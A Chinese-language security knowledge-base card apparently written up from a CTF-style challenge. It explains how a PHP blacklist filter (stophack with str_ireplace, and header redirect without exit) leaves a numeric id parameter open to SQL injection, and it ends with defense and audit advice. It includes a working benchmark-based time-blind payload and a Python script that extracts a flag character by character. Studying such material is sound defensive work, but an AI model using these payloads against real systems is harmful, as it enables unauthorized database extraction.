---
id: web-generic-sqli-str-ireplace-blacklist-no-exit-benchmark-time-blind
title: 过滤函数 stophack 用 str_ireplace 把命中词换成占位串且 header 跳转后不 exit：执行继续、查询照拼，数字型 id 处避开列表字符用 if/ascii/mid + benchmark 时间盲注逐字符读 flag
type: scenario
domain: web
path: web/generic/sqli
technique: str-ireplace-blacklist-replace-no-exit-benchmark-time-blind
tags:
- php
- sqli
- code-audit
- blacklist
- waf-bypass
- time-based
- blind
- benchmark
- mysql
- numeric-injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1424
  verified_at: '2026-12-20T13:00:14+08:00'
  notes: 已对照原文与图 7/8 核对；stophack 的 str_ireplace 名单、strip_tags、header(Location) 后无 exit、数字型 id 拼接、if/ascii/mid + benchmark 盲注脚本均一致（替换占位词原文为厂商拼音，卡片以占位词表述）
url: /docs/web/generic/sqli/web-generic-sqli-str-ireplace-blacklist-no-exit-benchmark-time-blind/
draft: false
kb_aliases:
- stophack 过滤绕过
- 黑名单替换为占位词但不退出
- header Location 后无 exit
- sleep 被过滤 benchmark 盲注
- 时间盲注 python timeout 判字符
- 数字型 id 拼接注入
- strip_tags 不防 SQL 注入
- str_ireplace 黑名单绕过
---

## 一句话结论

`index.php` 把 `$_GET['id']` 交给 `stophack()` 后直接拼 `SELECT * FROM students WHERE id=$id`。`stophack()` 用 `str_ireplace($replace, <占位词>, $string)` 把黑名单字符/词（`\ ' " / * %5C %22 %27 %2A ~ insert update delete into load_file outfile sleep`）替换成固定占位串、`strip_tags` 后，命中时只 `error_log` + `header('Location: /error/')` 却没有 `exit`——脚本继续、替换后的值照样进 SQL。只要 payload 不触发列表里的字符/词（数字型 `id` 不需要引号；不用 `*`、`/`、`~`、`sleep`），就完全不受过滤影响；错误不回显，用 `-1 or if(ascii(mid((select flag from flag),N,1))=C,benchmark(200000000,7^3^8),0)` 做时间盲注，Python 端 `timeout=2.0` 超时即判定该字符命中，逐位读出 flag。

## 原理

- **过滤函数的两处缺陷**（源码见原文截图）：`stophack($string)` 对数组递归；对字符串先 `$raw = $string;`，再 `$string = str_ireplace($replace, <占位词>, $string); $string = strip_tags($string); if($raw != $string){ error_log("Hacking attempt."); header('Location: /error/'); } return trim($string);`。
  1. 命中后只是替换为占位词并 header 跳转，**没有 exit/die/return 终止**——PHP 会继续执行到查询，`$id` 依旧是处理后的串；
  2. 替换并不删除也不报错中断，所以“黑名单外的原语”原样通过。
- **黑名单内容**：`array("\\", "'", "\"", "/", "*", "%5C", "%22", "%27", "%2A", "~", "insert", "update", "delete", "into", "load_file", "outfile", "sleep")`，`str_ireplace` 大小写不敏感。
  - `%5C/%22/%27/%2A` 是字面百分号串：PHP 已做 URL 解码，正常输入里不会再出现这种字面串，属无效项（只对二次编码输入有影响）。
  - 列表没有 `or`、`if`、`ascii`、`mid`、`substr`、`benchmark`、`select`、`from`、`where`、空格也未禁——这些原语直接可用。
- **注入点**：`if(isset($_GET['id']) && $_GET['id']){ $id = stophack($_GET['id']); $sql = "SELECT * FROM students WHERE id=$id"; $result = $conn->query($sql); ...}`。`id` 在数字型上下文，不需要引号闭合；命中行时页面回显 `id/name/email/score` 表格，SQL 出错不回显。
- **时间盲注**：`sleep` 被列入替换名单，改用 MySQL 的 `benchmark(count, expr)` 制造可控 CPU 延迟（原文引“mysql 延时注入新思路”的用法）。payload `-1 or if(ascii(mid((select flag from flag),N,1))=C,benchmark(200000000,7^3^8),0)` 让 `WHERE id=-1 or <expr>` 在字符猜对时执行 benchmark 造成明显延迟（`7^3^8` 只是可重复求值的表达式），否则立即返回；客户端 `requests` 设 `timeout=2.0`，超时（Timeout 异常）即说明该位等于当前候选字符。
- **为什么成立**：黑名单过滤必须“命中即终止 + 覆盖全部等价原语”才有意义；本例既没终止、又留下大批未列出的 SQL 函数，过滤等于只做了无害的字符串改写。

## 触发条件

- 请求参数经“黑名单替换/清洗”函数后直接拼进 SQL，且该函数命中后只替换/跳转而没有 exit/die/return。
- 注入点可为数字型上下文（无需引号）；若为字符串型则还需绕过 `'` 等字符。
- 黑名单未覆盖 `if/ascii/mid/substr/benchmark/or` 等原语；SQL 错误不回显但可观察响应时间（或页面差异）。
- MySQL/MariaDB（`benchmark` 可用，普通账号即可执行）。

## 利用步骤

1. 审计 `stophack()`：确认 `str_ireplace` 的名单、`header('Location: /error/')` 后没有 `exit`，以及 `WHERE id=$id` 的数字型拼接。
2. 设计 payload 时避开名单里的字符/词：不用 `'`/`"`/`*`/`/`/`~`、不写 sleep/insert/update/delete/into/load_file/outfile。
3. 用 `if(cond, benchmark(200000000, 7^3^8), 0)` 做延时 oracle：`-1 or if(ascii(mid((select flag from flag),N,1))=C,<延时>,0)`。
4. Python 脚本按位遍历字符集（`.-{}_` + 字母数字 + 结束符 `#`），每次请求 `timeout=2.0`，捕获超时异常即把该字符追加到 flag，进入下一位；读到结束符停止。
5. 对环境线程/负载敏感时，可先校准 benchmark 的 count 或加大 timeout 阈值。

## PoC

```python
import string, requests

charset = ".-{}_" + string.ascii_letters + string.digits + "#"
flag = ""
for i in range(1, 40):
    for ch in charset:
        if ch == "#":
            print("flag:", flag); raise SystemExit
        payload = ("-1 or if(ascii(mid((select flag from flag),%d,1))=%d,"
                   "benchmark(200000000,7^3^8),0)" % (i, ord(ch)))
        try:
            requests.get("http://target/index.php", params={"id": payload}, timeout=2.0)
        except requests.exceptions.Timeout:
            flag += ch
            break
```

（`benchmark` 的 count 可按目标机器速度调大/调小；`mid` 也可换 `substr`，`if` 可换 `case when`。）

## 变体与关联

- 名单里的 `%5C/%22/%27/%2A` 只在输入为二次 URL 编码（字面百分号串）时才会被换掉，说明作者把“编码后的样子”误当成了过滤项；正常单次编码请求不受影响。
- 命中黑名单时替换成占位词而不是删除：若业务词恰好包含被替换的子串（如 `into` 出现在别的单词里）会被破坏，可用来判断黑名单是否生效；本例不需要。
- `sleep` 被禁时的其它延时/布尔替代见 `web-generic-sqli-blind-filter-bypass-functions`（BENCHMARK、CASE WHEN、GET_LOCK、位运算等）。
- 关联卡：`web-generic-sqli-case-sensitive-blacklist-backslash-blind-ascii`（大小写错配 + 反斜杠吞引号的黑名单绕过，另一路）、`web-generic-sqli-blind-filter-bypass-functions`（BENCHMARK 延时原语）。

## 检测与防御

- 过滤命中必须立刻终止：`header('Location: ...'); exit;` 或直接抛异常/返回错误页；`header` 只是响应头，不会中断脚本。
- 不要用“替换/清洗”当消毒；数字型参数用 `intval()`/强制类型或预处理语句 `bind_param('i', ...)`。
- 代码审计特征：`str_ireplace`/`preg_replace` 黑名单 + `header('Location: ...')` 无 `exit`；`if($raw != $string)` 块内没有 return/die；数字型拼接 `WHERE id=$id`。
- 监控侧：日志出现 `Hacking attempt` 但同一请求仍返回正常业务内容，通常就是“命中未阻断”的过滤缺陷。
